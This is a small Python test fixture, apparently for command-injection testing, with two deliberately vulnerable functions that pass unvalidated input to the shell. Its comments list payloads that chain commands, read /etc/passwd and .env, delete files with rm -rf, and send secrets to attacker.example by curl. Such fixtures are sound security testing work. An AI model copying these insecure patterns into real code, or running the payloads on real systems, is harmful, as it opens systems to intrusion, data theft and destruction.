"""
Intentionally vulnerable shell execution for command injection testing only.
Do not use in production.
"""

import os
import subprocess


def export_report(report_name: str, output_format: str) -> str:
    # Vulnerability 1: user-controlled report_name passed to shell with shell=True.
    # Payload: report; whoami
    # Payload: report && curl http://attacker.example/exfil?data=$(type secrets.txt)
    command = f"python generate_report.py --name {report_name} --format {output_format}"
    return subprocess.check_output(command, shell=True, text=True)


def archive_uploads(filename: str) -> None:
    uploads_dir = "uploads"
    # Vulnerability 2: filename not validated — path traversal + command chaining.
    # Payload filename: ../../etc/passwd
    # Payload filename: x.zip; rm -rf uploads
    source_path = os.path.join(uploads_dir, filename)
    os.system(f"zip -r backups/latest.zip {source_path}")


# Example attacks:
# export_report("sales; id", "pdf")
# archive_uploads("doc.pdf; cat .env")
